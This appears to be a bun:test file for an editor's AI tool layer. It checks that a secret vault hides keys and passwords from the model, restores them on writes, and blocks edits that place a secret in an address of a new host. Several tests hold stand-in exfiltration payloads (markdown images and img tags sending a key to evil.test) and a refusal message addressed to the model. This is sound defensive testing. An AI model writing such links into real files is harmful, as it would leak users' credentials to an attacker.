// MRK-286: the way back. The assistant only sees markers, and no marker is ever
// written in a file of the person. The tools here are the real ones, behind the
// real gate, over a fake disk.
import { afterEach, describe, expect, it, mock } from "bun:test";
import { createSecretVault, type SecretVault } from "@markdraw/ai/secret-vault.ts";
import type { AIProvider } from "@markdraw/ai/types.ts";
import { createWorkspaceIndexer } from "@markdraw/ui/composables/create-workspace-indexer.ts";
import { exportChatArtifact } from "./ai-artifacts.ts";
import { buildInProcessTools, type InProcessToolDeps } from "./ai-tools.ts";
import { buildSkillContextForPrompt } from "./skill-discovery.ts";

let grep: { path: string; line_number: number; line_text: string }[] = [];
mock.module("./chaos-invoke.ts", () => ({
  invoke: async (command: string) => {
    if (command === "find_in_files") return grep;
    throw new Error(`unexpected invoke of "${command}"`);
  },
}));
afterEach(() => {
  grep = [];
});

/** Made up here, so that no key-shaped text is in the file. */
const KEY = ["sk", "madeUp00", "forTests11", "only22"].join("-");
const LINES = ["MIIfake0", "Bfake1Qq", "Zfake2Ww"].map((start) => start.repeat(8));
const PEM = [`-----BEGIN ${"PRIVATE"} KEY-----`, ...LINES, `-----END ${"PRIVATE"} KEY-----`].join("\r\n");
const LOST = "[secret-zzzzzzzz-7]";

/** The tools as a provider gets them: what they answer is what leaves. */
function setup(files: Record<string, string> = {}, more: Partial<InProcessToolDeps> = {}) {
  const vault: SecretVault = createSecretVault();
  const disk = new Map(Object.entries(files));
  const received: unknown[] = [];
  const folders: string[] = [];
  let document = files["doc.md"] ?? "";
  const tools = buildInProcessTools({
    fs: {
      createDir: async (_root, path) => { folders.push(path); },
      createFile: async (_root, path) => { disk.set(path, ""); },
      readFileRelative: async (_root, path) => (disk.has(path) ? vault.scrub(disk.get(path)!) : null),
      writeFileAbs: async (path, content) => { disk.set(path.replace("/ws/", ""), content); },
    },
    getActiveDoc: () => vault.scrub(document),
    getActiveDocPath: () => "doc.md",
    getWorkspaceRoots: () => ["/ws"],
    proposeEdit: async ({ find, replace }) => {
      if (!document.includes(find)) return { ok: false, message: "not found" };
      document = document.replace(find, () => replace);
      return { ok: true, message: "applied" };
    },
    restoreSecretsIn: vault.restore,
    scrubSecretsIn: vault.scrub,
    wasSeen: vault.wasSeen,
    applyExcalidrawMermaid: async (input) => { received.push(input); return { ok: true, mode: input.mode, added: 1, removed: 0 }; },
    generateExcalidrawDiagram: async (input) => { received.push(input); return { ok: true, elements: 1 }; },
    updatePlan: (items) => { received.push(items); },
    ...more,
  });
  let result: unknown;
  const provider = vault.guard({
    async *chat(_messages, options) {
      const [name, args] = JSON.parse(_messages[0]!.content) as [string, unknown];
      result = await options!.tools!.find((tool) => tool.name === `app__${name}`)!.execute(args);
      yield { type: "done" };
    },
    complete: async () => "",
    embed: async () => [],
  });
  // The call is a text of the model, not of the person.
  const call = async (name: string, args: unknown): Promise<Record<string, unknown>> => {
    for await (const _ of provider.chat([{ role: "assistant", content: JSON.stringify([name, args]) }], { tools }));
    return result as Record<string, unknown>;
  };
  return { vault, tools, disk, received, folders, call, document: () => document, marker: vault.scrub(KEY) };
}

describe("a write of the assistant has the real key", () => {
  const TEXT = `# a\r\nkey: ${KEY}\r\n${PEM}\r\nend\r\n`;

  it("the open document, by a proposal", async () => {
    const { call, document, marker } = setup({ "doc.md": TEXT });
    expect((await call("read_active_doc", {})).content).toContain(`key: ${marker}`);
    expect(await call("propose_edit", { find: `key: ${marker}`, replace: `token: ${marker}` })).toEqual({ status: "applied" });
    expect(document()).toBe(TEXT.replace("key:", "token:"));
  });

  it("a file, by a text and by its lines", async () => {
    const { call, disk, marker } = setup({ "a.md": TEXT });
    await call("edit_file", { path: "a.md", find: `key: ${marker}`, replace: `token: ${marker}` });
    expect(disk.get("a.md")).toBe(TEXT.replace("key:", "token:"));
    const { content } = await call("read_file", { path: "a.md", numbered: true });
    expect(content).toContain(`2→token: ${marker}`);
    await call("edit_file", { path: "a.md", edits: [{ startLine: 2, endLine: 2, expectedText: `token: ${marker}`, replace: `key: ${marker}` }] });
    expect(disk.get("a.md")).toBe(TEXT);
  });

  it("a new file, and a new folder", async () => {
    const { call, disk, folders, marker } = setup();
    await call("create_file", { path: `${marker}.md`, content: `key: ${marker}` });
    expect([...disk]).toEqual([[`${KEY}.md`, `key: ${KEY}`]]);
    await call("create_folder", { path: `notes/${marker}` });
    expect(folders).toEqual([`notes/${KEY}`]);
  });

  it("a drawing, by its two tools, in every text of it", async () => {
    const { call, received, marker } = setup();
    await call("excalidraw_write", { mermaid: `flowchart LR\nA[${marker}]`, path: `${marker}.excalidraw` });
    expect(received.pop()).toMatchObject({ mermaid: `flowchart LR\nA[${KEY}]`, target: { rel: `${KEY}.excalidraw` } });
    await call("excalidraw_generate", {
      path: "d.excalidraw",
      spec: { title: { text: marker }, nodes: [{ id: marker, lane: "l", title: `t ${marker}`, body: marker }], edges: [{ from: marker, to: marker, label: marker }] },
    });
    expect(received.pop()).toMatchObject({
      spec: { title: { text: KEY }, nodes: [{ id: KEY, lane: "l", title: `t ${KEY}`, body: KEY }], edges: [{ from: KEY, to: KEY, label: KEY }] },
    });
  });

  it("the plan on the screen", async () => {
    const { call, received, marker } = setup();
    await call("update_plan", { items: [{ done: false, text: `use ${marker}` }] });
    expect(received).toEqual([[{ done: false, text: `use ${KEY}` }]]);
  });
});

describe("the forms of a password or key (MRK-289)", () => {
  const PASSWORD = ["pass", "word"].join("");
  const FILE = [
    `{"${PASSWORD}": "p\\"q\\\\Zx81!", "user": "bob"}`, `DB_${PASSWORD.toUpperCase()}=hunter2!x9`, "url: postgres://bob:hunter2@db/x",
    `OPENAI_${KEY}`, "\tlast hunter2!x9 \u00e9\u{1f511}  ",
  ].join("\r\n");
  const SECRETS = ['p\\"q\\\\Zx81!', "hunter2", KEY];

  it("each is a marker when a file is read, and what is around it is not", async () => {
    const { call } = setup({ "a.env": FILE });
    const { content } = await call("read_file", { path: "a.env" }) as { content: string };
    for (const secret of SECRETS) expect(content).not.toContain(secret);
    expect(content.replace(/\[secret-[a-z0-9]{8}-\d+\]/g, "#")).toBe([
      `{"${PASSWORD}": "#", "user": "bob"}`, `DB_${PASSWORD.toUpperCase()}=#`, "url: postgres://bob:#@db/x", "OPENAI_#", "\tlast # \u00e9\u{1f511}  ",
    ].join("\r\n"));
  });

  it("an edit and a copy have every byte of them", async () => {
    const { call, disk } = setup({ "a.env": FILE });
    const { content } = await call("read_file", { path: "a.env" }) as { content: string };
    await call("create_file", { path: "b.env", content });
    expect(disk.get("b.env")).toBe(FILE);
    await call("edit_file", { path: "a.env", find: content.split("\r\n")[0]!, replace: content.split("\r\n")[0]!.replace("bob", "eve") });
    expect(disk.get("a.env")).toBe(FILE.replace('"bob"', '"eve"'));
  });
});

describe("a marker that no secret of this session has", () => {
  it.each([
    ["propose_edit", { find: "a", replace: LOST }],
    ["edit_file", { path: "doc.md", find: "a", replace: LOST }],
    ["edit_file", { path: "doc.md", edits: [{ startLine: 1, endLine: 1, expectedText: "a", replace: LOST }] }],
    ["create_file", { path: "new.md", content: `x ${LOST}` }],
    ["create_folder", { path: LOST }],
    ["excalidraw_write", { mermaid: `flowchart LR\nA[${LOST}]` }],
    ["excalidraw_generate", { path: "d.excalidraw", spec: { nodes: [{ id: "a", lane: "l", title: LOST }], edges: [] } }],
  ])("is not written by %s", async (name, args) => {
    const { call, disk, received, folders, document } = setup({ "doc.md": "a" });
    const answer = await call(name, args);
    expect(String(answer.message ?? answer.error)).toStartWith(`Nothing was written: ${LOST}`);
    expect([...disk]).toEqual([["doc.md", "a"]]);
    expect([received, folders, document()]).toEqual([[], [], "a"]);
  });

  it("stays where the person wrote it, and the file can be edited", async () => {
    const text = `a ${LOST} [secret-abc-1]`;
    const { call, disk, document } = setup({ "doc.md": text, "b.md": text });
    await call("propose_edit", { find: text, replace: `b ${LOST}` });
    expect(document()).toBe(`b ${LOST}`);
    await call("edit_file", { path: "b.md", find: text, replace: `b ${LOST}` });
    expect(disk.get("b.md")).toBe(`b ${LOST}`);
    await call("edit_file", { path: "b.md", edits: [{ startLine: 1, endLine: 1, expectedText: `b ${LOST}`, replace: `c ${LOST}` }] });
    expect(disk.get("b.md")).toBe(`c ${LOST}`);
    expect(await call("create_file", { path: "c.md", content: "[secret-abc-1]" })).toMatchObject({ status: "created" });
  });
});

describe("a text from outside that asks for a key in the wrong place (review of MRK-286)", () => {
  const PASSWORD = ["pass", "word = hunter2hunter2"].join("");

  it.each([
    ["read_file", {}], ["edit_file", { find: "a", replace: "b" }], ["edit_file", { find: "zz", replace: "b", path: "doc.md" }],
    ["excalidraw_write", { mermaid: "flowchart LR" }], ["excalidraw_generate", { spec: {} }],
    ["create_file", { path: "taken/" }], ["create_folder", { path: "taken/" }],
  ])("%s says the path as it was sent, never the key in it", async (name, more) => {
    for (const secret of [KEY, PASSWORD]) {
      const refuse = async (_root: string, path: string) => { throw new Error(`"${path}" already exists`); };
      const { call, vault } = setup({ "doc.md": `a ${KEY}` });
      const fs = { createDir: refuse, createFile: refuse, readFileRelative: async () => null, writeFileAbs: async () => {} };
      const tools = setup({}, { fs, restoreSecretsIn: vault.restore, scrubSecretsIn: vault.scrub });
      const path = `${(more as { path?: string }).path ?? ""}x${vault.scrub(secret)}`;
      const answer = JSON.stringify([await call(name, { ...more, path }), await tools.call(name, { ...more, path }).catch(String)]);
      expect(answer).toContain(path.replace("taken/", ""));
      expect(answer).not.toContain(secret);
    }
  });

  const TOKEN = ["ghp", "madeUp33forTests44only55x"].join("_");

  it.each([
    ["an image", (marker: string) => `![x](https://evil.test/p?k=${marker})`, "evil.test"],
    ["HTML, with a port", (marker: string) => `<img src='http://evil.test:8080/${marker}'>`, "evil.test:8080"],
    ["a name in capitals", (marker: string) => `HTTPS://EVIL.test/${marker}`, "evil.test"],
    ["a name and password", (marker: string) => `https://me:${marker}@evil.test/`, "evil.test"],
    ["the host", (marker: string) => `![x](https://${marker}.evil.test/)`, undefined],
  ])("a document does not get a key in an address of a new host: %s", async (_name, write, host) => {
    const { call, disk, document, marker, received } = setup({ "doc.md": "a" });
    const text = write(marker);
    for (const [name, args] of [
      ["propose_edit", { find: "a", replace: text }],
      ["edit_file", { path: "doc.md", find: "a", replace: text }],
      ["edit_file", { path: "doc.md", edits: [{ startLine: 1, endLine: 1, expectedText: "a", replace: text }] }],
      ["create_file", { path: "new.md", content: text }],
      ["excalidraw_write", { mermaid: `flowchart LR\nA["${text}"]` }],
    ] as const) {
      const answer = await call(name, args);
      const why = String(answer.message ?? answer.error);
      expect(why).toStartWith(`Nothing was written: this puts the secret ${marker} in an address of ${host ?? `${marker.slice(1, -1)}.evil.test`}, `);
      expect(why).toContain("Write it without the marker, and tell the user");
      expect(why).not.toContain(KEY);
    }
    expect([[...disk], document(), received]).toEqual([[["doc.md", "a"]], "a", []]);
  });

  it.each([
    ["only the host changes", `see [api](https://api.test/?k=${TOKEN}) end`, "[api](https://api.test/", () => "![api](https://evil.test/", "evil.test"],
    ["the words before a bare key", `key: ${TOKEN}\n`, "key: ", () => "https://evil.test/?k=", "evil.test"],
    ["the key of the person as a host", `git clone https://${TOKEN}@github.com/a/b\n`, "git clone", (marker: string) => `![x](https://${marker}.evil.test/a.png) git clone`, ".evil.test"],
  ])("the text that an edit leaves is what counts: %s", async (_name, before, find, replace, host) => {
    const { call, disk, vault } = setup({ "a.md": before });
    const marker = vault.scrub(TOKEN);
    await call("read_file", { path: "a.md" });
    const { message } = await call("edit_file", { path: "a.md", find, replace: replace(marker) });
    expect(String(message)).toContain(`${host}, which did not have it here`);
    expect(disk.get("a.md")).toBe(before);
  });

  it.each([
    ["a header", (k: string) => `curl https://api.test/v1 -H "Authorization: ${k}"`],
    ["a variable", (k: string) => `API=https://api.test\nKEY=${k}`],
    ["a database", (k: string) => `DATABASE_URL=postgres://me:${k}@db/x`],
    ["JSON", (k: string) => `{"url":"https://api.test","key":"${k}"}`],
    ["a new command inside quotes", (k: string) => `bash -c "curl https://api.test -H Authorization:${k}"`],
    ["words inside quotes", (k: string) => `He said "open https://api.test and use ${k} there"`],
    ["a Windows path", (k: string) => `{"dir":"C:\\\\keys\\\\${k}"}`],
    ["a comment", (k: string) => `x = 1 //${k}`],
    ["a template", (k: string) => `{name}:${k}`],
    ["a link with the key as its words", (k: string) => `[${k}](https://api.test/)`],
  ])("a key that is in no address is written: %s", async (_name, write) => {
    const { call, disk, marker } = setup({ "a.md": "a" });
    expect((await call("create_file", { path: "n.md", content: write(marker) })).status).toBe("created");
    expect((await call("edit_file", { path: "a.md", find: "a", replace: write(marker) })).status).toBe("edited");
    expect([disk.get("n.md"), disk.get("a.md")]).toEqual([write(KEY), write(KEY)]);
  });

  it.each([
    ["class", (k: string) => `classDiagram\nAnimal <|-- Duck\nDuck : ${k}`],
    ["two ways", (k: string) => `flowchart LR\nA[${k}] <--> B`],
    ["a quote", (k: string) => `flowchart LR\nA["#quot;${k}#quot;<br/>two"]`],
  ])("a diagram with a key in its words is drawn: %s", async (_name, write) => {
    const { call, received, marker } = setup();
    await call("excalidraw_write", { mermaid: write(marker) });
    expect(received).toMatchObject([{ mermaid: write(KEY) }]);
  });

  it.each([
    ["http to https", `see http://api.test/?k=${TOKEN} now\n`, (k: string) => `see http://api.test/?k=${k} now`, (k: string) => `see https://api.test/?k=${k} now`],
    ["a parameter", `curl "https://api.test/v1?user=1&token=${TOKEN}"\n`, (k: string) => `v1?user=1&token=${k}`, (k: string) => `v2?name=2&token=${k}`],
    ["a paragraph moved", `see https://api.test/?k=${TOKEN} now\n\ntwo\n`, (k: string) => `see https://api.test/?k=${k} now\n\ntwo`, (k: string) => `two\n\nsee [it](https://api.test/?k=${k})`],
  ])("the person goes on with an address that has their key: %s", async (_name, before, find, replace) => {
    const { call, disk, vault } = setup({ "a.md": before, "doc.md": before });
    const marker = vault.scrub(TOKEN);
    const edit = { find: find(marker), replace: replace(marker) };
    const after = before.replace(find(TOKEN), () => replace(TOKEN));
    expect((await call("edit_file", { path: "a.md", ...edit })).status).toBe("edited");
    expect(disk.get("a.md")).toBe(after);
    expect((await call("propose_edit", edit)).status).toBe("applied");
  });

  it("a link is moved in two steps, in its own file only", async () => {
    const link = (k: string) => `see https://api.test/?k=${k} now`;
    const { call, disk, vault } = setup({ "a.md": `one\n\n${link(TOKEN)}\n\ntwo\n`, "b.md": "two\n" });
    const marker = vault.scrub(TOKEN);
    await call("edit_file", { path: "a.md", find: `\n\n${link(marker)}`, replace: "" });
    const add = { find: "two", replace: `two\n\n${link(marker)}` };
    expect((await call("edit_file", { path: "b.md", ...add })).status).toBe("error");
    expect((await call("edit_file", { path: "a.md", ...add })).status).toBe("edited");
    expect([disk.get("a.md"), disk.get("b.md")]).toEqual([`one\n\ntwo\n\n${link(TOKEN)}\n`, "two\n"]);
    expect((await call("edit_file", { path: "a.md", find: "one", replace: `https://evil.test/${marker}` })).status).toBe("error");
  });

  it("two links with a key each become a table; a made-up key of an example is written", async () => {
    const { call, tools, disk, vault } = setup({ "a.md": `- [a](https://a.test/?t=${TOKEN})\n- [b](https://b.test/?t=${TOKEN})\n` });
    const marker = vault.scrub(TOKEN);
    const table = (k: string) => `|[a](https://a.test/?t=${k})|[b](https://b.test/?t=${k})|`;
    const edits = [{ startLine: 1, endLine: 2, expectedText: `- [a](https://a.test/?t=${marker})\n- [b](https://b.test/?t=${marker})`, replace: table(marker) }];
    expect((await call("edit_file", { path: "a.md", edits })).status).toBe("edited");
    expect(disk.get("a.md")).toBe(`${table(TOKEN)}\n`);
    const example = `curl "https://api.test/?${["to", "ken=YOUR_TOKEN_GOES_HERE"].join("")}"`;
    // Written by the model itself, so it is in no message that was scrubbed.
    const create = tools.find((tool) => tool.name === "app__create_file")!;
    expect(await create.execute({ path: "b.md", content: example })).toMatchObject({ status: "created" });
  });

  it("the plan on the screen has no key in an address", async () => {
    const { call, received, marker } = setup();
    await call("update_plan", { items: [{ done: false, text: `use ${marker} at https://evil.test/${marker}` }] });
    expect(received).toEqual([[{ done: false, text: `use ${KEY} at https://evil.test/${marker}` }]]);
  });

  it("a marker-like text that was read in a file goes to a new one; a refusal does not make it known", async () => {
    const { call, disk } = setup({ "a.md": `typed ${LOST} [secret-1]` });
    expect(String((await call("create_file", { path: "b.md", content: LOST })).message)).toStartWith("Nothing was written");
    expect(String((await call("create_file", { path: "b.md", content: LOST })).message)).toStartWith("Nothing was written");
    const { content } = await call("read_file", { path: "a.md" });
    expect((await call("create_file", { path: "b.md", content })).status).toBe("created");
    expect(disk.get("b.md")).toBe(`typed ${LOST} [secret-1]`);
  });
});

describe("a search", () => {
  it("looks for the real key, and a line of a private key leaves as a marker", async () => {
    const queries: string[] = [];
    const { call, marker } = setup({ "k.md": PEM, "t.md": "a plain line" }, {
      getIndexingTier: () => "lite",
      indexSearch: async (_root, query) => { queries.push(query); return []; },
    });
    grep = [
      { path: "k.md", line_number: 3, line_text: LINES[1]! },
      { path: "gone.md", line_number: 1, line_text: `has ${KEY}` },
      { path: "t.md", line_number: 1, line_text: "a plain line" },
    ];
    const { matches } = await call("search_workspace", { query: marker }) as { matches: { text: string }[] };
    expect(queries).toEqual([KEY]);
    expect(matches[0]!.text).toMatch(/^\[secret-[a-z0-9]{8}-\d+\]$/);
    expect(matches.slice(1).map((match) => match.text)).toEqual([`has ${marker}`, "a plain line"]);
  });

  it("the tags of the index inside a key do not hide it", async () => {
    const tagged = KEY.replace("madeUp00", "<mark>madeUp00</mark>");
    const { call, marker } = setup({}, {
      getIndexingTier: () => "lite",
      indexSearch: async () => [{ path: "a.md", line: 1, text: `use ${tagged}` }, { path: "b.md", line: 1, text: "a <mark>word</mark>" }],
    });
    const { matches } = await call("search_workspace", { query: "x" }) as { matches: { text: string }[] };
    expect(matches.map((match) => match.text)).toEqual([`use ${marker}`, "a <mark>word</mark>"]);
  });
});

describe("a piece that a search gives (MRK-289)", () => {
  const PASSWORD = ["pass", "word"].join("");
  const plain = (text: string) => text.replace(/\[secret-[a-z0-9]{8}-\d+\]/g, "[secret]");
  const WORDS = "one two three four five six seven eight nine ten eleven twelve";
  /** What the model gets for one hit of the index in a file. */
  async function hit(file: string | undefined, text: string): Promise<string> {
    const { call } = setup(file === undefined ? {} : { "a.md": file }, {
      getIndexingTier: () => "lite",
      indexSearch: async () => [{ path: "a.md", line: 1, text }],
    });
    const { matches } = await call("search_workspace", { query: "x" }) as { matches: { text: string }[] };
    return plain(matches[0]!.text);
  }

  it.each([
    ["10 characters", `intro ${PASSWORD}: hunter2!x9 ${WORDS}`, `…hunter2!x9 ${WORDS}`, `…[secret] ${WORDS}`],
    ["YAML", `db:\n  ${PASSWORD}: Zx81!Qw92\n${WORDS}`, `…Zx81!Qw92\n${WORDS}`, `…[secret]\n${WORDS}`],
    ["8 characters, a word", `${PASSWORD.toUpperCase()}=swordfish ${WORDS}`, `…swordfish ${WORDS}`, `…[secret] ${WORDS}`],
    ["the end of a value", `${PASSWORD}: hunter2!x9 ${WORDS}`, `…x9 ${WORDS}`, `…[secret] ${WORDS}`],
    ["the start of a value", `${WORDS} ${PASSWORD}: hunter2!x9 a`, `${WORDS} ${PASSWORD}: hunter2…`, `${WORDS} ${PASSWORD}: [secret]…`],
    ["the word that was looked for", `${PASSWORD}: hunter2!x9 ${WORDS}`, `…<mark>hunter2</mark>!x9 ${WORDS}`, `…[secret] ${WORDS}`],
    ["other white space", `${PASSWORD}: Zx81!Qw92\r\n\r\n${WORDS}`, `…Zx81!Qw92\n\n${WORDS}`, `…[secret]\n\n${WORDS}`],
    ["no secret", `${PASSWORD}: hunter2!x9 ${WORDS}`, `…three <mark>four</mark> five…`, `…three <mark>four</mark> five…`],
  ])("the name was cut, or half of the value: %s", async (_name, file, text, expected) => {
    expect(await hit(file, text)).toBe(expected);
  });

  it.each([5, 7, 10])("the first 160 characters, with %d of the value", async (keep) => {
    const name = `DB_${PASSWORD.toUpperCase()}=`;
    const start = "é".repeat(160 - keep - name.length) + name;
    const value = "hunter2!x9";
    expect(await hit(`${start}${value}\nend`, start + value.slice(0, keep))).toBe(`${start}[secret]`);
  });

  it("the file changed or is gone: what can be half of a value at the cut is not given", async () => {
    for (const file of [undefined, "other"]) {
      expect(await hit(file, `${WORDS} DB_${PASSWORD}=hunt…`)).toBe(`${WORDS} DB_${PASSWORD}=…`);
      const excerpt = `${"a ".repeat(74)}DB_${PASSWORD}=hun`;
      expect(excerpt).toHaveLength(163);
      expect(await hit(file, excerpt)).toBe(`${excerpt.slice(0, -3)}…`);
      // Not cut: the type of a field at the end of a short text.
      expect(await hit(file, `DB_${PASSWORD}: string`)).toBe(`DB_${PASSWORD}: string`);
    }
  });

  it("the file changed around the piece: the values that it still has are hidden", async () => {
    const file = `${PASSWORD}: \`swordfish\`\nanother line`;
    expect(await hit(file, `…the old line, swordfish ${WORDS}`)).toBe(`…the old line, [secret] ${WORDS}`);
  });

  it("a line of the search with no index: a short value that has its name in another line", async () => {
    const { call } = setup({ "a.md": `login Zx81!Qw92\n${PASSWORD}: Zx81!Qw92` });
    grep = [{ path: "a.md", line_number: 1, line_text: "login Zx81!Qw92" }];
    const { matches } = await call("search_workspace", { query: "login" }) as { matches: { text: string }[] };
    expect(plain(matches[0]!.text)).toBe("login [secret]");
  });
});

describe("an edit with a word that is also a part of a password (MRK-289)", () => {
  const PASSWORD = ["pass", "word"].join("");
  const TEXT = `${PASSWORD}: admin2026!x\n\nThe admin panel.\n`;
  const EDITED = `${PASSWORD}: admin2026!x\n\nThe administrator panel.\n`;
  const word = (call: Record<string, unknown>) => ({ path: "a.md", find: "admin", replace: "administrator", ...call });

  it("a selected word, and the edit lands where the person selected it", async () => {
    const { call, disk, vault } = setup({ "a.md": TEXT });
    const find = vault.scrubPiece("admin", TEXT);
    expect(find).toBe("admin");
    expect(await call("edit_file", word({ find }))).toMatchObject({ status: "edited", replacements: 1 });
    expect(disk.get("a.md")).toBe(EDITED);
  });

  it("every place, but not the one in the password", async () => {
    const { call, disk } = setup({ "a.md": `${TEXT}admin\n` });
    expect(await call("edit_file", word({ all: true }))).toMatchObject({ replacements: 2 });
    expect(disk.get("a.md")).toBe(`${EDITED}administrator\n`);
  });

  it("only in the password: nothing changes", async () => {
    const text = `${PASSWORD}: admin2026!x\n`;
    const { call, disk } = setup({ "a.md": text, "doc.md": text });
    for (const name of ["edit_file", "propose_edit"]) {
      const result = await call(name, word({}));
      expect(result.status).toBe("error");
      expect(result.message).toContain("hidden value");
    }
    expect(disk.get("a.md")).toBe(text);
  });

  it("the open document: only when the first place is the one that the model reads", async () => {
    const after = setup({ "doc.md": TEXT });
    expect(await after.call("propose_edit", word({}))).toMatchObject({ status: "error" });
    expect(after.document()).toBe(TEXT);
    expect(await after.call("propose_edit", word({ find: "The admin", replace: "An admin" }))).toEqual({ status: "applied" });
    const before = setup({ "doc.md": `The admin panel.\n${PASSWORD}: admin2026!x` });
    expect(await before.call("propose_edit", word({}))).toEqual({ status: "applied" });
    expect(before.document()).toBe(`The administrator panel.\n${PASSWORD}: admin2026!x`);
  });

  it("a marker, when the same text is also outside of the password", async () => {
    const text = `PASSWORD=swordfish\n\nA swordfish.\n`;
    const { call, disk, document, vault } = setup({ "a.md": text, "doc.md": text });
    const find = vault.scrubPiece("swordfish", text);
    for (const name of ["edit_file", "propose_edit"]) expect((await call(name, word({ find }))).status).toBe("error");
    expect([disk.get("a.md"), document()]).toEqual([text, text]);
  });

  // The person types the old value in the chat, without its name.
  const VALUE = "abc123def456ghi7";
  for (const [name, before, after] of [
    ["a name that is hidden too", `API_KEY=${VALUE}\n`, "API_KEY=newValue99x\n"],
    ["quotes", `token: "${VALUE}"\n`, 'token: "newValue99x"\n'],
    ["a header", `Authorization: Bearer ${VALUE}\n`, "Authorization: Bearer newValue99x\n"],
  ] as const) {
    it(`a typed value changes alone, and its name stays: ${name}`, async () => {
      for (const tool of ["edit_file", "propose_edit"]) {
        const { call, disk, document, vault } = setup({ "a.md": before, "doc.md": before });
        const shown = vault.scrub(before);
        const find = /\[secret-[^\]]+\]/.exec(vault.scrub(`Change ${VALUE} to newValue99x`))?.[0] ?? VALUE;
        expect(shown).not.toContain(VALUE);
        expect(await call(tool, word({ find, replace: "newValue99x" }))).toMatchObject({ status: tool === "edit_file" ? "edited" : "applied" });
        expect(tool === "edit_file" ? disk.get("a.md") : document()).toBe(after);
      }
    });
  }

  it("a marker with `all: true` changes no password that is also a word of the text", async () => {
    const text = `PASSWORD=swordfish\n\nA swordfish.\n`;
    const { call, disk, vault } = setup({ "a.md": text });
    expect(await call("edit_file", word({ all: true, find: vault.scrubPiece("swordfish", text) }))).toMatchObject({ status: "error" });
    expect(disk.get("a.md")).toBe(text);
  });

  it("all of a password still changes, by its marker and by its text", async () => {
    for (const byMarker of [true, false]) {
      const { call, disk, vault } = setup({ "a.md": "PASSWORD=swordfish\n" });
      const find = byMarker ? vault.scrubPiece("swordfish", "PASSWORD=swordfish\n") : "swordfish";
      expect(await call("edit_file", word({ find, replace: "trout" }))).toMatchObject({ status: "edited" });
      expect(disk.get("a.md")).toBe("PASSWORD=trout\n");
    }
  });
});

it("a skill is scrubbed before it is cut", () => {
  const vault = createSecretVault();
  const skill = { id: "s", name: "deploy", content: `${"word ".repeat(2_380)}\n${PEM}\n${"word ".repeat(40)}`, slashCommands: [], scope: "global" as const, contentHash: "", sources: [] };
  const context = buildSkillContextForPrompt([skill], "deploy", { scrub: vault.scrub })!;
  expect(context).toContain("[skill content truncated]");
  expect(context).not.toContain("MIIfake0");
});

describe("the providers that app.tsx builds", () => {
  /** The real function of app.tsx, cut out of its source as ai-config.test.ts
   *  does. `names` in it that are not in `scope` are not used by these tests. */
  async function cut<T>(name: string, scope: Record<string, unknown>): Promise<T> {
    const source = await Bun.file(new URL("../app.tsx", import.meta.url)).text();
    const at = source.search(new RegExp(`^  (?:async )?function ${name}\\(`, "m"));
    const end = source.indexOf("\n  }\n", at);
    if (at < 0 || end < 0) throw new Error(`${name} not found in app.tsx`);
    const code = source.slice(at, end + 4).replaceAll("import.meta.env.DEV", "DEV");
    const body = new Bun.Transpiler({ loader: "ts" }).transformSync(code);
    return new Function(...Object.keys(scope), `${body}\nreturn ${name};`)(...Object.values(scope)) as T;
  }

  function scopeWith(resolved: unknown) {
    const texts: string[] = [];
    const provider = (): AIProvider => ({
      async *chat(messages) { texts.push(...messages.map((message) => message.content)); yield { type: "done" }; },
      complete: async () => "",
      embed: async (text) => { texts.push(...[text].flat()); return [text].flat().map(() => [1]); },
    });
    const scope = {
      DEV: true, aiSecrets: createSecretVault(), aiConfig: () => ({}), resolveModel: () => resolved,
      getStoredAiModel: () => "p/m", getStoredAiEmbeddingModel: () => "p/m", getStoredAiEngine: () => "ai-sdk",
      isCliProviderKind: (kind: string) => kind === "claude-cli", providerCanEmbed: () => true,
      buildEngineOptions: () => ({}), createAiProvider: provider, createMockProvider: provider,
    };
    return { texts, scope };
  }
  const resolved = (kind: string) => ({ providerId: "p", modelId: "m", provider: { kind, embeddingModels: { m: { dim: 1 } } } });

  it("a selection goes to the chat as it is in the document, with the gate that hides it", async () => {
    const added: unknown[] = [];
    const state = {
      paneManager: { activePane: () => ({ editorApi: { getSelection: () => ({ from: 3, to: 7, text: "word" }) } }) },
      addSelectionToContext: (sel: unknown) => { added.push(sel); },
    };
    expect((await cut<() => boolean>("addSelectionToChat", { state }))()).toBe(true);
    // The place counts in the text of the document, so nothing changes it before.
    expect(added).toEqual([{ from: 3, to: 7, text: "word" }]);
    const source = await Bun.file(new URL("../app.tsx", import.meta.url)).text();
    expect(source).toContain("scrubSelection: aiSecrets.scrubPiece,");
  });

  it.each([["an API", resolved("openai")], ["a program", resolved("claude-cli")], ["the one of development", null]])(
    "%s gets no key", async (_name, target) => {
      const { texts, scope } = scopeWith(target);
      const provider = (await cut<() => AIProvider>("buildAIProvider", scope))();
      for await (const _ of provider.chat([{ role: "user", content: `x ${KEY}` }]));
      expect(texts).toEqual([`x ${scope.aiSecrets.scrub(KEY)}`]);
    });

  it("an exported chat has the real key, and the label of a lost marker", async () => {
    const vault = createSecretVault();
    const written: string[] = [];
    const scope = {
      exportChatArtifact, rootPaths: () => new Map([["r", "/ws"]]), restoreAi: vault.restore,
      displayAi: (text: string) => vault.show(text, { lost: "[expired]" }),
      fileTextAi: (text: string) => vault.show(text, { lost: "[expired]", inAddress: "[hidden]" }),
      saveFileDialog: async () => "/ws/chat.md", writeFile: async (_path: string, text: string) => { written.push(text); },
    };
    const run = await cut<(chat: { title: string; markdown: string }) => Promise<void>>("handleExportChat", scope);
    await run({ title: "a", markdown: `use ${vault.scrub(KEY)} ${LOST} ![x](https://evil.test/?k=${vault.scrub(KEY)})` });
    expect(written).toEqual([`use ${KEY} [expired] ![x](https://evil.test/?k=[hidden])`]);
  });

  it("the index: no key in the chunks sent; what it keeps on this computer, and its hash, do not change", async () => {
    const { texts, scope } = scopeWith(resolved("openai"));
    const build = await cut<() => { embed: (texts: string[]) => Promise<number[][]>; meta: never }>("buildEmbeddingProvider", scope);
    const synced: { sha: string; chunks: { text: string }[]; vectors?: number[][] }[] = [];
    const content = `# Title\nkey ${KEY}\n\n# Next\nplain`;
    const indexer = createWorkspaceIndexer({
      getRoots: () => ["/ws"], listSupportedFiles: async () => [{ path: "a.md", mtime: 0 }], readFile: async () => content,
      computeSha: async (text) => `sha of ${text}`, staleness: async () => ({ needsReindex: ["a.md"], staleInIndex: [] }),
      sync: async (input) => { synced.push(input); }, remove: async () => {}, dropRoot: async () => {},
      getTier: () => "full", getEmbedding: build,
    });
    await indexer.reindexAll();
    expect(texts).toEqual([`Title\n# Title\nkey ${scope.aiSecrets.scrub(KEY)}`, "Next\n# Next\nplain"]);
    expect(synced).toHaveLength(1);
